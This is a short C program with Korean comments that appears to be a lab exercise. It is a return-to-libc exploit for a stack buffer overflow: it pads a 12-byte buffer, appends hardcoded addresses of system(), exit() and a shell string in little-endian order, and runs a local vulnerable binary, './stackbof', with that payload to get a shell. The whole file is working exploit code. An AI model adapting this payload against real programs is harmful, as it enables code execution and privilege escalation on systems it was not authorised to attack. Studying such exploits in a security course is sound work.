#include <stdio.h>
#include <stdlib.h> 
#include <string.h> 
#include <unistd.h> 

#define BUFSIZE 12

int main(int argc, char **argv) {
    int  i;
    char buf[BUFSIZE + sizeof(u_long)*3 + 1];
    long sysaddr=0x00168950;
    long exitaddr=0x0015eaa0;
    long shaddr=0x002652fa;

      /* 배열(12바이트)에 더미(‘A’)를 채움 */
   memset(buf, 'A', BUFSIZE);
   buf[BUFSIZE + sizeof(u_long)*3] = '\0'; 

     /* 주소값들을 리틀엔디안으로 저장 */
   for (i=0; i < sizeof(sysaddr); i++) {
      buf[BUFSIZE+i] = ((u_long)sysaddr >> (i*8)) & 0x000000FF;
	}
   for (i=0; i < sizeof(exitaddr); i++) {
      buf[BUFSIZE+sizeof(sysaddr)+i] = ((u_long)exitaddr >> (i*8)) & 0x000000FF;
	}
   for (i=0; i < sizeof(shaddr); i++) {
      buf[BUFSIZE+sizeof(sysaddr)+sizeof(exitaddr)+i] = ((u_long)shaddr >> (i*8)) & 0x000000FF;
	}

   execl("./stackbof", "stackbof", buf, NULL);
	
   return 0;
}
